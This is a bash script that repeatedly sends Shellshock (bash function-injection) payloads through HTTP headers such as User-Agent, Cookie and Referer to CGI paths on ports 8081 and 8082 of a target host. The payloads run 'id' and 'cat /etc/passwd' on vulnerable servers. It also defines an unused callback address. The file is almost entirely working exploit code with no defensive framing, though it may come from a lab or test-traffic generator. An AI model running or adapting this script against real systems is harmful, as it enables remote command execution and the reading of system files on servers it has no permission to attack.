#!/usr/bin/env bash
TARGET="${1:-192.0.2.141}"
DURATION="${2:-120}"
END_TIME=$(( $(date +%s) + DURATION ))
CALLBACK="203.0.113.66"
SHELLSHOCK_PAYLOADS=(
    "() { :; }; echo Content-Type: text/plain; echo; echo Vulnerable"
    "() { :; }; /bin/bash -c 'id'"
    "() { :; }; /bin/bash -c 'cat /etc/passwd'"
    "() { ignored; }; echo Content-Type: text/html; echo; echo ShellShock"
)
CGI_PATHS=("/cgi-bin/test.cgi" "/cgi-bin/status" "/cgi-bin/printenv" "/cgi-bin/bash")
HEADERS=("User-Agent" "Referer" "Cookie" "X-Forwarded-For" "Accept-Language")
echo "[SHOCK] Shellshock → $TARGET (${DURATION}s)"
ITER=0
while (( $(date +%s) < END_TIME )); do
    for port in 8081 8082; do
        for path in "${CGI_PATHS[@]}"; do
            for payload in "${SHELLSHOCK_PAYLOADS[@]}"; do
                for header in "${HEADERS[@]}"; do
                    (( $(date +%s) >= END_TIME )) && break 4
                    curl -sf -H "${header}: ${payload}" --connect-timeout 2 --max-time 3 "http://${TARGET}:${port}${path}" -o /dev/null 2>/dev/null || true
                done
            done
        done
    done
    ITER=$(( ITER + 1 )); sleep 1
done
echo "[SHOCK] Done — $ITER iterations"
